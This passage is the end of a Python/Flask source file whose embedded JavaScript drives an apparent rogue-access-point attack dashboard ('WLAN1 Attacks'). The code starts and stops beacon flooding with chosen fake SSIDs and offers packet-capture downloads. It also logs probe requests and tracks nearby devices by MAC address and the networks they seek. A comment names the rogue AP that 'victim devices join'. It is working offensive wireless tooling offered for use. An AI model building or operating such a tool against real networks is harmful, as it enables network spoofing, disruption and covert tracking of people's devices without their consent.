        dl.textContent = 'Download ' + s.pcap;
        dl.className = 'btn btn-acc';
        dl.style.marginTop = '8px';
        dl.style.display = 'inline-flex';
        st.after(dl);
      } else {
        st.style.color = 'var(--warn)';
      }
    }
  }, 2000);
}

async function startFlood() {
  const raw = document.getElementById('bf-ssids').value;
  const ssids = raw.split('\n').map(s=>s.trim()).filter(Boolean);
  if (!ssids.length) { alert('Enter at least one SSID'); return; }
  const r = await api('/api/wlan1/beacon-flood/start', 'POST', {ssids});
  const st = document.getElementById('bf-status');
  if (r.ok) {
    st.textContent = 'Flooding ' + r.ssid_count + ' SSIDs (PID ' + r.pid + ')';
    st.style.color = 'var(--red)';
  } else {
    st.textContent = 'Error: ' + r.error;
  }
  updateBeaconStatus();
}

async function stopFlood() {
  const r = await api('/api/wlan1/beacon-flood/stop', 'POST');
  document.getElementById('bf-status').textContent = 'Stopped.';
  document.getElementById('bf-status').style.color = 'var(--dim)';
  document.getElementById('bf-active-ssids').innerHTML = '';
}

async function updateBeaconStatus() {
  const r = await fetch('/api/wlan1/beacon-flood/status');
  const d = await r.json();
  const st = document.getElementById('bf-status');
  if (d.running) {
    st.textContent = 'ACTIVE — flooding ' + (d.ssids||[]).length + ' SSIDs (PID ' + d.pid + ')';
    st.style.color = 'var(--red)';
    document.getElementById('bf-active-ssids').innerHTML =
      '<div style="font-size:0.75rem;color:var(--dim);margin-top:4px">' +
      (d.ssids||[]).map(s=>'<span class="badge bb" style="margin:2px">'+s+'</span>').join(' ') + '</div>';
  }
}
updateBeaconStatus();

// Auto-refresh probes
async function refreshProbes() {
  const r = await fetch('/api/probes');
  const data = await r.json();
  const t = document.getElementById('probe-tbody');
  if (!data.length) {
    t.innerHTML = '<tr><td colspan="5" style="text-align:center;color:var(--dim)">No probes yet</td></tr>';
    return;
  }
  t.innerHTML = data.map(p => '<tr><td><code style="font-size:0.75rem">'+esc(p.mac)+'</code></td><td><strong>'+esc(p.ssid)+'</strong></td><td style="font-size:0.75rem;color:var(--dim)">'+esc(p.first_seen)+'</td><td style="font-size:0.75rem;color:var(--dim)">'+esc(p.last_seen)+'</td><td style="text-align:center">'+esc(p.count)+'</td></tr>').join('');
}
setInterval(refreshProbes, 5000);

// Auto-refresh tracker
const ptColors = {'probe-req':'bb','beacon':'bg','data':'bw','deauth':'br','mgmt':''};
async function refreshTracker() {
  const r = await fetch('/api/tracker');
  const data = await r.json();
  const t = document.getElementById('tracker-tbody');
  if (!data.length) {
    t.innerHTML = '<tr><td colspan="6" style="text-align:center;color:var(--dim)">No devices seen yet</td></tr>';
    return;
  }
  t.innerHTML = data.slice(0,100).map(d => {
    const types = Object.entries(d.packet_types||{}).sort((a,b)=>b[1]-a[1]).slice(0,4)
      .map(([k])=>'<span class="badge '+(ptColors[k]||'')+'">'+esc(k)+'</span>').join(' ');
    return '<tr><td><code style="font-size:0.75rem">'+esc(d.mac)+'</code></td><td style="font-size:0.75rem;color:var(--dim)">'+esc(d.first_seen)+'</td><td style="font-size:0.75rem;color:var(--dim)">'+esc(d.last_seen)+'</td><td>'+types+'</td><td style="font-size:0.75rem;color:var(--acc)">'+(d.ssids||[]).slice(0,3).map(esc).join(', ')+'</td><td style="text-align:center">'+esc(d.count||0)+'</td></tr>';
  }).join('');
}
setInterval(refreshTracker, 10000);
</script>"""

    return page('WLAN1 Attacks', content, 'wl', js)

try:
    from extensions import register_extensions
    register_extensions(app)
except Exception as _e:
    print("[WARN] extensions:", _e)


if __name__ == '__main__':
    os.makedirs('/var/log/pinapple', exist_ok=True)
    os.makedirs('/etc/pinapple', exist_ok=True)
    # The dashboard is reachable on every interface it binds to — including
    # wlan0, the rogue AP that victim devices join. Set PINAPPLE_BIND to the
    # management IP (e.g. the eth0 address) to keep it off the client network.
    # Defaults to all interfaces to preserve documented behavior.
    bind_host = os.environ.get('PINAPPLE_BIND', '0.0.0.0')
    bind_port = int(os.environ.get('PINAPPLE_PORT', '8080'))
    app.run(host=bind_host, port=bind_port, debug=False)
